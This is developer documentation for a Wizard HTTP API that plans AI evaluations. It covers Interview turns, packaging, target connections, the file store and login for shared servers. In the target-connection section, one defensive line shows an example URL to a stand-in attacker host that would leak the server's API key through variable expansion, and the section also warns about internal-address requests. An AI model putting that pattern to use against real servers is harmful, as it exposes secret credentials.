# Use the Wizard HTTP API

The Wizard API runs the same Interview as the [web client](web.md). Use it to add evaluation
planning to another application or workflow. See the [Wizard overview](../wizard.md) for the
evaluation terms.

All routes start with `/api/v1/wizard`. Open `http://localhost:8001/docs` for the complete OpenAPI
schemas and named examples.

## Before you start

Install and start the API from the repository root:

```bash
make install-api
cp .env.example .env
make run-api
```

Set `OPENAI_API_KEY` in `.env`, and `OPENAI_BASE_URL` when you do not use the default OpenAI
endpoint. See the [model guide](../models.md) for the variables of each role. The API starts when a
setting is missing. `GET /api/v1/models` returns the model name, its source, and the configured
status of each role, never a key or a URL. Until the interview role is configured, the Interview routes return
503 `model_unavailable`. The interview role also matches each Criterion to a library grader. The examples use `http://localhost:8001` and require `curl`
and `jq`.

The Interview routes are stateless. Your client owns the Interview state. The API also has
store routes that can save it for you. See [Save Interviews in the store](#save-interviews-in-the-store).

| Client rule | Required action |
|---|---|
| Save progress | Save the complete `state` from each successful lifecycle response. |
| Send progress | Send that state unchanged with the next `/turn` or `/end` request. |
| Read progress | Check `outcome` after every `/start`, `/turn`, or `/end` response. |
| Prevent stale answers | Use the `request_id` from the latest `state.pending` screen. |
| Keep files | Store original documents until packaging is complete. State contains no file bytes. |

The examples keep the latest successful response in `interview.json`. This is the only saved
Interview file.

```text
config and optional document extraction
                    │
                    ▼
                  start
                    │
                    ▼
                  turn ◄──────────────────────┐
                    │                         │
                    ├─ awaiting_response ─────┘
                    ├─ done ────────────────► compile or package
                    └─ optional end ─────────► awaiting_response or done
```

### Read client configuration

`GET /config` returns the opening copy, Perspectives, ARC capabilities, and document limits.

```bash
curl --fail-with-body http://localhost:8001/api/v1/wizard/config
```

Use the returned IDs in the start request. An empty capability selection is valid.

### Extract document text

`POST /documents/extract` is optional. Call it before `/interview/start`, or before a turn that
adds documents.

```bash
curl --fail-with-body http://localhost:8001/api/v1/wizard/documents/extract \
  -F 'files=@policy.pdf'
```

The response contains a `documents` list with canonical file names and extracted text. The route
supports UTF-8 TXT, Markdown, YAML, JSON, CSV, PDF text layers, and DOCX files. It does not run OCR. Add the returned
list to the start request, or to the `documents` field of a turn.

Keep each original file. If a Scenario uses it, send the original bytes to `/package`.

## Review controls

A Choice request carries `sections`. Each `ReviewSection` has an `id`, a finished `title`, a
`parent`, and `options`. A section with `parent: null` is a Profile section heading, and its `id`
is a Profile section ID (`behaviours`, `personas`, `scenarios`, or `test-cases`). A section with a
`parent` is a group heading inside it, such as a Feature. A section with no cards still shows its
options. Each card has `profile_section_id`, which tells which Profile section holds it, and
`section_id`, which names its group heading. `profile_section_id` on the request identifies the
active review. Nested `details` components contain expandable content. `muted: true` on a component
marks supporting detail, such as Grader settings. Table `columns` contain finished cell text.
Render supplied controls and preserve their IDs.

Review options use one action set. The `target` of each option is an ID, and the package finds what
the ID names:

| `action` | `target` | Result |
|---|---|---|
| `add` | A parent ID, or `features`, `personas`, `scenarios`, `tasks` | Opens a typed form for a new child |
| `edit` | An item ID | Opens a typed form with the current values |
| `remove` | An item ID | Removes the item and its dependants |
| `tick`, `cover` | An item ID | Applies the patch on the option |
| `back`, `continue` | None | Moves between steps |

`Option.hint` is finished supporting text for a short label, such as a Behaviour description for
the chip `EB-1`. `Card.show_id` is false when the item ID only repeats the name, as on Persona and
Scenario cards. `Option.icon` is `pencil`, `plus`, `trash`, or null. `Option.label` is complete text, such as
"Delete Answer quality". Show it as the tooltip or in place of the icon. When `Option.confirm` is
set, show its text and send the option only after the user confirms. A card has a checkbox
(`selected` is not null) only when one of its options toggles it.

A Choice request with `feedback_placeholder` accepts `{"type": "choice", "feedback": "..."}`.
Send this with the pending request ID. Feedback cannot accompany selections or field values.
Corrections apply in one turn. Keep the review visible while the response is pending. A
correction from feedback can also set a Behaviour's `measured` flag and a Task's `num_trials`.

A Form request has prefilled `fields[].value` and a finished `submit_label`. An edit form has
`purpose: "edit"`. Save uses the submitted text. Only a field with `required: true` must be
nonblank. A rejected required field keeps the pending form unchanged for correction. A field with
`choices` is a dropdown: show each `FormChoice.label` and send its `value`. A field with
`multiple: true` takes several choices; send the values as one comma-separated text.
`FormField.column` names the table column of the cell that the field edits, so a door can edit a
row in place.
`used_combinations` lists value sets that other items use, such as
`{"persona": "P-1", "scenario": "S-1"}`. Disable a choice that would complete one. The package
checks again and keeps the form open with a warning when a pair is in use.

A Form request with `cancellable: true` accepts a normal turn with response
`{"type": "form", "cancelled": true, "values": {}}`. Use the pending request ID. Cancellation returns
to review without changing the Specification. Cancellation with nonempty values is rejected.

A Test Case row is a `ScenarioCard`. Its `selected` value is true when the Test Case is included
in the evaluation, and its `tick` option changes that. The selection is in
`InterviewState.excluded_tasks`. Readiness, the totals, and `/package` use only the selected
Test Cases. A Scenario that no selected Test Case uses is left out of the package.

Back is accepted while a Form request is pending at any step after Clarify. Send
`{"type": "choice", "selected": ["back"]}` with the form's request ID. The form closes with no
change, and the step before opens. A completed Interview has no pending request. Send the same
Back response with `request_id: ""` to reopen the Test Case review. This clears `confirmed`, and
Continue completes the Interview again.

## Start an Interview

`POST /interview/start` creates the first state and pending screen.

| Request field | Required | Description |
|---|---|---|
| `description` | Yes | Description of the target. |
| `known_capability_ids` | No | Capability IDs from `/config`. The list can be empty. |
| `capability_confidence` | No | `low`, `medium`, or `high`. |
| `perspective` | No | Defaults to `end_user`; other values come from `/config`. |
| `documents` | No | Output from `/documents/extract`, or document names without text. |

Supply `known_capability_ids` and `capability_confidence` together, or omit both. Both can also
be null. Omitted evidence is stored as `state.context.capability_evidence: null`. It means
unspecified. It does not mean an empty selection or low confidence. IDs and confidence are
validated when supplied. Perspective and supplied capability context guide each model call.

A minimal start request is `{"description": "A research assistant that cites its sources."}`.

Example request:

```json
{
  "description": "A research assistant that answers policy questions and cites its sources.",
  "perspective": "end_user",
  "known_capability_ids": [],
  "capability_confidence": "low",
  "documents": []
}
```

A successful response contains these control fields:

| Response field | Description |
|---|---|
| `type` | `success`. |
| `state` | Complete client-held Interview state. |
| `state.pending` | The screen that needs an answer. |
| `stage` | Current Interview stage. |
| `missing` | Structured gaps that stop completion. |
| `outcome` | `awaiting_response` or `done`. |

Save the successful response as `interview.json`:

```bash
if response=$(curl --fail-with-body http://localhost:8001/api/v1/wizard/interview/start \
  -H 'Content-Type: application/json' \
  --data '{
    "description": "A research assistant that answers policy questions and cites its sources.",
    "perspective": "end_user",
    "known_capability_ids": [],
    "capability_confidence": "low"
  }') &&
  printf '%s\n' "$response" | jq -e '.type == "success"' > /dev/null; then
  printf '%s\n' "$response" > interview.json
else
  printf '%s\n' "$response"
fi
```

Do not rebuild state from the visible Specification or from an abbreviated response example.

## Answer a turn

`POST /interview/turn` answers `state.pending`. Repeat it while `outcome` is
`awaiting_response`.

| Request field | Description |
|---|---|
| `state` | Complete `state` from `interview.json`. |
| `request_id` | Exact ID from `state.pending.request_id`. |
| `response` | Typed answer that matches `state.pending.type`. |
| `documents` | Optional. New documents to add with this answer, in the format of the start request. |

### Add documents on a turn

A turn can add documents at any stage. The API appends them to `state.context.documents` in the
returned state, and each later model call can read them. The full list has the limits of the
start request: the document count, the text size, and one name for each document. A turn that
breaks a limit gets 422 and changes nothing.

```json
{
  "state": {"...": "the complete state from interview.json"},
  "request_id": "req-...",
  "response": {"type": "chat", "text": "Use the escalation policy for the Criteria."},
  "documents": [{"name": "escalation.md", "text": "Escalate a complaint within one day."}]
}
```

The wizard tells the model which documents are new on that turn. A new document alone changes
no Specification content. To use it, say so in the text of a `chat` response or in the
`feedback` of a `choice` response. The new names are also available as Test Case files.

Read the next screen with:

```bash
jq '{outcome, pending: .state.pending}' interview.json
```

### Chat

For `pending.type: "chat"`, send text:

```json
{
  "type": "chat",
  "text": "Policy analysts use it to compare new guidance with existing policy."
}
```

### Choice

For `pending.type: "choice"`, send offered option IDs:

```json
{
  "type": "choice",
  "selected": ["continue"]
}
```

Options can occur in `pending.options`, warnings, cards, or card components. Form an option ID by
joining its non-empty `action`, `target`, and `via` values with colons. For example,
`{"action":"cover","target":"S-1","via":"EB-2"}` becomes `cover:S-1:EB-2`.

Send only enabled options from the current screen. Multiple selections are valid when
`pending.multi` is true.

Choice screens can also contain number or file-list fields. Use the field ID as a key in `values`:

```json
{
  "type": "choice",
  "values": {
    "trials:S-1": 5,
    "files:S-1": ["policy.pdf"]
  }
}
```

### Form

For `pending.type: "form"`, use the exact field IDs from `pending.fields`:

```json
{
  "type": "form",
  "values": {
    "target_name": "Policy assistant"
  }
}
```

### Submit the turn

Set `answer` to one of the response objects above. Build the turn request from
`interview.json`, then save the successful result back to the same file:

```bash
answer='{"type":"chat","text":"Policy analysts compare new guidance."}'
request=$(jq -c --argjson answer "$answer" \
  '{state: .state, request_id: .state.pending.request_id, response: $answer}' \
  interview.json)

if response=$(curl --fail-with-body http://localhost:8001/api/v1/wizard/interview/turn \
  -H 'Content-Type: application/json' \
  --data-binary "$request") &&
  printf '%s\n' "$response" | jq -e '.type == "success"' > /dev/null; then
  printf '%s\n' "$response" > interview.json
else
  printf '%s\n' "$response"
fi
```

Read the new pending screen before the next answer. The request ID, response type, and offered
options can change after every turn.

## Finish and create the output

A normal final `/interview/turn` can return `outcome: "done"`. You can then compile or package the
Specification.

### Finish early

`POST /interview/end` asks the Wizard to complete the remaining work and validate the Specification. It
is optional.

Send the complete saved state from `interview.json`, then save the successful result back to the
same file:

```bash
request=$(jq -c '{state: .state}' interview.json)

if response=$(curl --fail-with-body http://localhost:8001/api/v1/wizard/interview/end \
  -H 'Content-Type: application/json' \
  --data-binary "$request") &&
  printf '%s\n' "$response" | jq -e '.type == "success"' > /dev/null; then
  printf '%s\n' "$response" > interview.json
else
  printf '%s\n' "$response"
fi
```

A successful response has two possible outcomes:

| Outcome | Next action |
|---|---|
| `awaiting_response` | Save the returned state and continue with `/interview/turn`. |
| `done` | Compile `state.specification` or package the full `state`. |

HTTP 200 confirms that the operation succeeded. Check `outcome` to learn whether the Interview is
complete. If the Wizard cannot complete the Interview, the API returns HTTP 400 with the code
`completion_failed`. See [Handle errors and resume](#handle-errors-and-resume).

### Compile or package

Use either endpoint after `/turn` or `/end` returns `done`.

| Endpoint | Input | Output | Use |
|---|---|---|---|
| `POST /compile` | `state.specification` as JSON | `specification.yaml` as a string and `specification` with assigned Task IDs | Store or display YAML yourself. |
| `POST /package` | One JSON form field: `state` for Interviews or `specification` for manual exports; an optional `connection` with `specification`; fixture file parts | `YYYYMMDD-HHMMSS-interview-<random>.zip` | Download a portable specification. |

Compile directly from `interview.json`:

```bash
jq '.state.specification' interview.json | \
  curl --fail-with-body http://localhost:8001/api/v1/wizard/compile \
    -H 'Content-Type: application/json' \
    --data-binary @-
```

Package directly from `interview.json`:

```bash
jq -c '.state' interview.json | \
  curl --fail-with-body http://localhost:8001/api/v1/wizard/package \
    -F 'state=<-' \
    --remote-name --remote-header-name
```

Add one `-F 'files=@<path>'` part for each original fixture referenced by the completed Specification.
The response `Content-Disposition` header supplies the ZIP filename, `<id>.zip`, where `<id>` is
`YYYYMMDD-HHMMSS-interview-<random>` at the time of the request. The ZIP contains
`interviews/<id>/interview_state.json`, `specifications/<id>/specification.yaml`, and
`specifications/<id>/fixtures/`. In run mode, it also contains
`specifications/<id>/target-binding.yaml`. The API compiles the Specification directly from the supplied state and
saves that same state with its current JSON format. Send exactly one source field; requests
with both `state` and `specification` are rejected.

For a manual export, send the user-authored Specification in the `specification` form field.
The manual ZIP uses the `<id>` `YYYYMMDD-HHMMSS-manual-<random>`. It contains the same
`specifications/<id>/` folder and no `interviews/` folder.

To run a manual export, also send a `connection` form field. Its value is a connection as JSON,
in the same shape as `state.context.connection`. The ZIP then contains
`specifications/<id>/target-binding.yaml`, and `specification.yaml` names the generic runner and
the binding file. This is the same export as an Interview with that connection. The API applies the
same validation as `POST /connection/check`. A binding that is not valid gives a 400
`validation_error`. Its message names each field and its reason, and never the value. Send
`connection` only with `specification`. An Interview keeps its connection in its state, so a
request with `state` and `connection` gives a 400 `validation_error`.

```bash
curl --fail-with-body http://localhost:8001/api/v1/wizard/package \
  -F 'specification=<specification.json' \
  -F 'connection=<connection.json' \
  -F 'files=@policy.pdf' \
  --remote-name --remote-header-name
```

The API retains no uploaded bytes or experiment files. A successful package response contains
a generated Specification and marks a completed export. Extract the archive into `evaluations/`
and use its Specification folder as the Engine input. For example, run
`metis engine run --input-dir evaluations/specifications/20261117-160005-interview-x9abc`. Task
fixture references stay relative to `fixtures/` in that folder. Wizard exports contain no Testbed caches or score files.

## Connect the target

A target binding tells the Engine how to reach the target. See
[Connect the target](../wizard.md#connect-the-target) for the fields and the rules. Each secret
field takes the name of an environment variable, never its value.

| Endpoint | Body | Response |
|---|---|---|
| `POST /connection/check` | `{"binding": {...}}` | `binding` (the valid binding, or `null`), `errors` as `loc` and `msg` only, `live`, `probes`, and `status` |
| `POST /connection` | `{"state": ..., "connection": ... or null}` | The state with the connection set or removed |

A binding that is not valid gives a 200 response with `errors`. No error repeats the value that
was rejected. A request with the wrong shape gives a 422 response. Its message names each field
and its reason, and never the input.

An API that listens on `127.0.0.1`, `localhost`, or `::1` runs for one user, so it also reports
each named variable as set or not set in its own environment, fetches the OpenAPI document or
loads the start page, and checks that the API server answers. Any other API only validates the
binding: `live` is `false` and `status` is `unchecked`, because a server that fetches any URL that
a client sends is a risk. `METIS_API_CONNECTION_CHECK=1` or `0` overrides this.

The API reads the `HOST` variable to know its address. Start the API with `metis-api`, which
listens on that same address. If you start Uvicorn directly with a `--host` option, also set
`HOST` to that address, or the live check can be on for a server that other computers can reach.

The API puts a value from its own environment into a URL that it requests only for a variable
that `METIS_WORKSHOP_ENV` names. Each user account can already read those values. See
[Turn on login for a shared server](#turn-on-login-for-a-shared-server). The API expands no
other variable. Otherwise a client could send
`https://attacker.example/${OPENAI_API_KEY}` and receive the server's key. A `spec_url` or
`start_url` that names any other `${NAME}` variable is not requested: its probe says so, and
`status` is `unchecked`. To check that URL, run `metis wizard connect` on the computer that has
the variables.

The live check still sends requests to any other URL that a client gives, including an internal
address that only the API host can reach. Set `METIS_API_CONNECTION_CHECK=1` on a shared server
only when that is acceptable.

Check a binding:

```bash
curl --fail-with-body http://localhost:8001/api/v1/wizard/connection/check \
  -H 'Content-Type: application/json' \
  -d '{"binding": {"schema_version": 1, "identity": {"name": "Policy assistant"},
       "transport": "http", "spec_url": "${APP_URL}/openapi.json",
       "auth": {"secret_env": "APP_KEY"}}}'
```

To start in run mode, put a connection in the start request:

```json
{
  "description": "A research assistant for policy analysts.",
  "known_capability_ids": [],
  "capability_confidence": "medium",
  "connection": {
    "transport": "http",
    "binding": {"schema_version": 1, "identity": {"name": "Policy assistant"},
                "transport": "http", "spec_url": "${APP_URL}/openapi.json"},
    "status": "unchecked"
  }
}
```

The connection travels in `state.context.connection`. Prompts and the model never read it. A
spec-only state has no `connection` key. To add or replace the connection later, send the state
to `POST /connection` and save the returned state. `POST /package` then adds
`specifications/<id>/target-binding.yaml`, and `specification.yaml` names the generic runner and
the binding file.

## Handle errors and resume

All failures contain `type`, `code`, `message`, and `retryable`. Interview failures can also contain
a safe `state` and `missing` entries.

| HTTP status | Code | Client action |
|---|---|---|
| 400 | `request_id_mismatch` | Reload the latest pending screen and prepare its answer again. |
| 400 | `response_type_mismatch`, `response_not_offered` | Match the current screen type and offered IDs. |
| 400 | `no_pending_request` | Check `outcome`; a complete Interview can be compiled or packaged. |
| 400 or 422 | `validation_error` | Correct the request fields or types. |
| 400 | `completion_failed` | Read `missing` and continue the Interview. |
| 400 | `compilation_failed` | Supply a runnable Specification and all referenced fixture files. |
| 400 | Document error codes | Correct the file type, content, count, or size using limits from `/config`. |
| 503 | `model_unavailable` | Keep saved state and retry when `retryable` is true. |
| 500 | `internal_error` | Keep saved state and inspect the API logs. |

Write only successful lifecycle responses to `interview.json`. If a request fails, keep the last
successful file. Use a returned safe state to prepare the corrected request.

To resume, load `interview.json`, check `outcome`, and read `state.pending`. The API needs no
server-side Interview ID. Process one request at a time. Keep a separate display transcript when
you need the complete conversation; Interview state contains only recent history.

Keep the `specification` returned by `/compile` when the request contains new Tasks
with blank IDs. Submit that Specification on later edits and to `/package`. Task IDs
are assigned by the backend. Keep them when editing a Task. A Task is unique by its Persona and
Scenario pair. `specification.yaml` is the only YAML file in the archive.

## Save Interviews in the store

The store routes save an Interview record for your client. The Interview routes do not use them.
The web client uses them to keep its Interviews. A record is the JSON that the web client keeps:
its id, title, stage, times, `state`, display `transcript`, and `fixtures` file list.

| Route | Purpose |
|---|---|
| `GET /api/v1/targets` | List the saved Targets, newest first, and the rows that cannot be read. |
| `PUT /api/v1/targets/{target_id}/interview` | Save the record and its new files. |
| `GET /api/v1/targets/{target_id}/interview` | Read the record. |
| `GET /api/v1/targets/{target_id}/interview/files/{name}` | Read one saved file. |
| `GET /api/v1/targets/{target_id}/specification` | Read the last Specification and its input folder. |
| `DELETE /api/v1/targets/{target_id}` | Delete the Target, its record, and its files. |

The save is a multipart form. The `record` part is a file that contains the record JSON. Send each new file as a part
named `files`, with the file name from the record. A file that the store already
has needs no part. The store keeps only the files that the record refers to.

Each file of the record has its own name. This includes the `fixtures` and the files of each
transcript `outbound`. Two names that differ only by case are the same name. A record with two
files of the same name gets 400 `validation_error`, and the store does not change. To add a file
whose name is taken, give it a new name first. The web client adds ` (2)`, ` (3)`, and so on
before the extension. A save that fails does not change the stored files.

A file name is one portable name without a path. It has no control character and none of the
characters `< > : " | ? *`, and it does not end with a dot or a space. It is not a Windows device
name such as `CON` or `COM1`, with or without an extension. A name that breaks this rule gets 400
`validation_error`. The web client applies the same rule when a user adds a file.

```bash
curl --fail-with-body -X PUT \
  -F record=@record.json \
  -F files=@policy.pdf \
  http://localhost:8001/api/v1/targets/20261112-101500-interview/interview
```

The Target id is also the name of its folder. It has 1 to 64 letters, digits, `-` or `_`. The
web client uses `YYYYMMDD-HHMMSS-interview-<random>`, in the local time of the first message,
for example `20261112-101500-interview-k7mwp`. A `metis wizard init` folder has a name of the
same form. The `created_at` of the record tells one Interview
from another. A save with the id of another Interview gets 409 `target_exists` and the store does
not change. The web client then saves again with `-2`, `-3`, and so on at the end of the id.

For an existing saved Interview, the store keeps the record and its files. It prepares a missing
completed Specification when you first read its Specification route. A compilation error affects
that request; you can still read and edit the Interview.

When the saved state is done, the API compiles the Specification. It writes the Specification
and an input folder for `metis engine simulate --input-dir`. If the Specification does not
compile, the save gets 400 `compilation_failed` and the store does not change. A missing Target
or file gets 404 `not_found`.

The API keeps its store in the project folder. Start the API with
`metis-api --project-dir PATH` to choose that folder. Without the option, the project folder is
the nearest folder at or above the working directory that has a `pyproject.toml`. When no such
folder is found, it is the working directory. `metis engine simulate` uses the same rule.

- Everything is in the `evaluations/` folder of the project folder. The database is
  `evaluations/metis.db`. Set `METIS_DATABASE_URL` to use another database.
- The Interview of each Target is in `evaluations/interviews/<target_id>/`, the same layout as
  the CLI wizard. `interview_state.json` holds the state of the Interview, and `documents/` holds
  the files that you upload.
- `evaluations/specifications/<target_id>/` holds the Specification. Give this folder to
  `metis engine simulate --input-dir`. The `input_dir` field of the Specification response is its
  path, for example `evaluations/specifications/20261117-143000-interview-k7mwp`.
- The engine writes each Experiment to `evaluations/experiments/<specification-id>-YYYYMMDD-HHMMSS/`.
  A delete of the Target removes its Interview folder and its Specification folder, and keeps its
  Experiment folders.

## Turn on login for a shared server

Login is off by default. Then each route is open, which is correct for an API on your own
computer. Turn login on when many people use one METIS server, for example in a workshop.

Set these variables in the environment of the API, then start it:

```bash
METIS_LOGIN=1
METIS_JOIN_TOKEN=<a long random value>
METIS_ADMIN_TOKEN=<a different long random value>
METIS_ADMIN_USERNAME=<your username>
METIS_ADMIN_PASSWORD=<a long random password>
```

`METIS_JOIN_TOKEN` is the join token, which participants type on the login page.
`METIS_ADMIN_TOKEN` is the admin token, for your own scripts. Do not give it to participants.
Both are optional. Make each with a tool such as `openssl rand -hex 32`.
`METIS_ADMIN_USERNAME` and `METIS_ADMIN_PASSWORD` name the admin of the server. Set both or
neither. At each start, the API makes this user account or sets its password. Login has no limit
on the number of tries, so use a long random password.

Participants can also use the METIS CLI on their own computers. For this, they need some
values of the server, such as the Langfuse keys of the target. Name these variables in
`METIS_WORKSHOP_ENV`, separated by commas:

```bash
METIS_WORKSHOP_ENV=LANGFUSE_PUBLIC_KEY,LANGFUSE_SECRET_KEY,LANGFUSE_BASE_URL
```

The API reads their values at startup, also from `.env`. `GET /api/v1/workshop/env` returns each
variable that has a value, in the same order, and the web app shows them as `.env` lines under
**CLI settings** in the account menu. Without `METIS_WORKSHOP_ENV`, the route returns 404
`not_found`. The live connection check also puts these values into a `spec_url` or `start_url`
that names them, such as `${TOYAPP_API_URL}/openapi.json` for the demo Target. Each user account
with a login session can read these values. List only values for participants. Never list a model provider key or a `METIS_` variable.

The API does not start when one of these variables is set and `METIS_LOGIN` is not `1`, when the
two tokens are the same, when only one of the two admin variables is set, or when
`METIS_WORKSHOP_ENV` has a name that is not a variable name, a name that starts with `METIS_`,
or a name more than one time.

When login is on, each route under `/api` needs a login session. A request without one gets 401
`login_required`. The exceptions are `POST /api/v1/auth/login`, `POST /api/v1/auth/logout`,
and the user routes, which check their own credentials. `/health` is always open.

### Make a user account

An admin is a user account that can manage the other user accounts. The admin token has the
same power, with no login session. The join token can only make user accounts that are not
admins.

| Route | Purpose | Who can use it |
|---|---|---|
| `POST /api/v1/users` | Make a user account and return its credentials. | The join token, an admin, or the admin token |
| `GET /api/v1/users` | List the user accounts with their id, username, creation time, and admin flag. | An admin, or the admin token |
| `POST /api/v1/users/{username}/password` | Give a user account a new password and return it. | An admin, or the admin token |
| `DELETE /api/v1/users/{username}` | Delete a user account with its records and its folder. | An admin, or the admin token |

Send a token in an `Authorization: Bearer` header, over HTTPS. Do not put it in a URL. A request
with that header does not use its login cookie. An unknown token gets 401 `invalid_token`. A
caller that is not allowed gets 403 `admin_required`. With login off, each user route returns 404
`not_found`.

`POST /api/v1/users` takes an optional body `{"admin": true}` to make an admin. The join token
cannot send it.

A participant makes a user account with the join token:

```bash
curl -X POST https://metis.example/api/v1/users \
  -H "Authorization: Bearer $METIS_JOIN_TOKEN"
```

```json
{
  "id": "3f6c2a9d5b7e4c1e8a0f2d4b6c8e0a1c",
  "username": "curious-otter",
  "password": "k7mwp-3xr9t",
  "created_at": "2026-11-14T08:30:00Z",
  "admin": false
}
```

METIS makes the username and the password. This response is the only one of the API that has
the password, and the database keeps only a hash of it. Keep the password when you get it: no
route and no file gives it again. For debugging, the server writes `users/<user id>/user.json`
with the id, the username, and the times of creation, last login, and last write, so you can
tell which user account a folder belongs to. Each request makes one more user account. A user account
has no end date, and a person cannot change its credentials.

`POST /api/v1/users/{username}/password` gives a user account a new password and ends its login
sessions. The response has the shape above, and it is the only one that has the new password.

`DELETE /api/v1/users/{username}` deletes a user account with its Targets, their records, and the
folder `users/<user id>/`. You cannot undo it. It returns 204. An unknown username gets 404
`not_found`. The API refuses these deletes with 409:

- `cannot_delete_self`: the user account of your login session.
- `environment_admin`: the admin of `METIS_ADMIN_USERNAME`, which the server makes again at each
  start.
- `local_account`: the user account that holds the records of the server with login off.
- `run_in_progress`: a user account with an experiment that runs or waits in the queue. Stop it,
  then try again.

The join token cannot list, reset, or delete user accounts, and it cannot read records. You can
thus give it to each participant, and a website that gives credentials to its visitors can hold
it on its server. That website must decide who gets a user account, and how many. The admin token
opens only the user routes. Keep it for your own scripts.

Each new user account gets its own demo Target, the Northstar HR Assistant, with
a done Interview and one finished Experiment. See
[The demo Target](web.md#the-demo-target). A user account that exists before the server has
this feature does not get one. For a workshop, set up the server before you make the user
accounts:

- Run the [agentic-eval toy app](https://github.com/govtech-responsibleai/agentic-eval-toyapp)
  where the server can reach it, and set `TOYAPP_API_URL` to its address, for example
  `http://127.0.0.1:8000`. The Target binding of the demo reads this variable. The checks of
  `metis doctor` do not read it, so a server without it shows **Server ready** and the
  experiment fails when it starts.
- Set the model keys and the Langfuse keys that an experiment needs. See the
  [Engine guide](../engine.md).

A person can read the finished Experiment of the demo without these settings. Only a new
experiment needs them.

### Records of each user account

When login is on, each person sees only the records of their own user account: the Targets,
with their Interviews, files, Specifications, and Experiments. A record of another user account
gets 404 `not_found`, as a record that does not exist. A save with the Target id of another
user account gets 409 `target_exists`. Two user accounts can use the same Experiment folder name.

Each user account has its own project folder at `users/<user id>/` in the project folder of
the server. The layout inside it is the same as on your own computer, for example
`users/<user id>/evaluations/interviews/<target_id>/`. Every path in a request or a response is
relative to that folder. The database stays at `evaluations/metis.db` in the project folder of
the server, and that `evaluations/` folder holds no other files.

Records that a server saved with login off belong to the local user account. A user account of
a login does not see them.

### Log in and log out

| Route | Purpose |
|---|---|
| `POST /api/v1/auth/login` | Check a username and a password, and start a login session. |
| `POST /api/v1/auth/logout` | End the login session. |
| `GET /api/v1/auth/me` | Tell if login is on, and name the current user account and if it is an admin. |

`POST /api/v1/auth/login` takes `{"username": "...", "password": "..."}`. Correct credentials
return the user account and set the `metis_login` cookie. The cookie is HTTP-only and
`SameSite=Lax`. It is also `Secure` when `HOST` is not an address of the same computer, so serve
a shared server over HTTPS. Wrong credentials get 401 `invalid_credentials`. The check ignores
space around each value and the case of the username. The case of a password that METIS made
does not matter.

A login session ends at logout, or 30 days after the login. Then the person logs in again with
the same credentials.

`GET /api/v1/auth/me` returns `{"login": true, "user": {...}}` in a login session. With login
off it returns `{"login": false, "user": null}`. A browser client calls it first. A 401
`login_required` from this route, or from another route, means "show the login page".

When login is on, a request that changes data must come from a page of the METIS server. A
browser request from a page of another website gets 403 `cross_site_request`. The API reads
the `Sec-Fetch-Site` header that the browser sets, and the `Origin` header for a browser that
does not set it. A request from a program has neither header and is not affected.
